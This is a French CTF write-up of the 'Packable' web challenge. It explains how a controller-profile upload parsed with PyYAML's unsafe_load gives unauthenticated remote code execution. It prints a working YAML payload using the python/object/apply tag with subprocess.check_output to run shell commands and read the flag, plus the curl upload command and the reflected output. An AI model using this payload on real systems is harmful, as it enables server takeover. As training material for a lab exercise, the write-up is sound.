---
title: "Packable — désérialisation PyYAML non authentifiée"
category: "Web"
difficulty: "Easy"
ctf: "HackTheWeb 2026"
competition: hacktheweb-2026
date: 2026-12-05
points: 100
tags:
  - deserialization
  - yaml
  - pyyaml
  - rce
  - webverselabs
summary: "L'import d'un profil de contrôleur .yml est parsé avec yaml.unsafe_load : le tag !!python/object/apply donne une RCE non authentifiée, la sortie étant reflétée dans le champ name."
lang: fr
---

*HackTheWeb CTF 2026 (WebverseLabs × Peshawar Pentesters) — write-up individuel, joué sous le pseudo **r0r0**. Flags volontairement masqués (`WEBVERSE{REDACTED}`).*

## Briefing

> **PAC-JACK** is a browser remake of the maze arcade classic. The cabinet lets you **import a controller profile** so your key bindings travel with you from machine to machine.

L'import d'un profil désérialisé côté serveur : piste de **désérialisation non sécurisée**.

## Recon

Trois pages : `/` (vitrine), `/import` (upload d'un profil `.yml`, champ `profile`), `/replays/` (dossier public où les profils importés sont sauvegardés).

L'indice décisif apparaît dans le fichier `.txt` régénéré après un upload bénin :

```
buttons: {'up': 'KeyW', 'down': 'KeyS', 'chomp': 'Space'}
```

Les **quotes simples** sont le `repr()` d'un `dict` Python : backend **Python**, parsing **YAML**.

## Exploitation

Le handler d'import fait, en substance :

```python
import yaml
data = yaml.unsafe_load(uploaded_file)   # sink PyYAML classique
...
name = data["name"]                       # reflété dans la réponse HTML
```

`yaml.unsafe_load()` autorise les tags `!!python/object/...`. `!!python/object/apply:<callable> [args]` **appelle** la fonction à la désérialisation. Comme `name` est ré-affiché dans la page « PROFILE LOADED », on y place la sortie de la commande.

Payload `exploit.yml` :

```yaml
name: !!python/object/apply:subprocess.check_output [["sh","-c","id; ls -la /; cat /flag* 2>/dev/null"]]
scheme: 8-way
buttons: {}
```

Envoi :

```bash
curl -sk -F 'profile=@exploit.yml;type=application/x-yaml' \
  https://<host>/import
```

Réponse (champ `name` reflété) :

```
Rebuilt controller profile  b'uid=1100(packable) gid=1100(packable) groups=1100(packable)
...
WEBVERSE{REDACTED}
'
```

> La sortie est aussi sauvegardée dans `/replays/<slug>-<ts>.txt`, lisible via HTTP — vecteur d'exfiltration alternatif si la réflexion dans `name` était filtrée.

## Récapitulatif

**Chaîne :** upload d'un profil `.yml` sur `/import` → `yaml.unsafe_load()` (PyYAML) → tag `!!python/object/apply:subprocess.check_output` → **RCE non authentifiée** (user `packable`) → sortie reflétée dans `name` (ou lue dans `/replays/*.txt`) → flag.
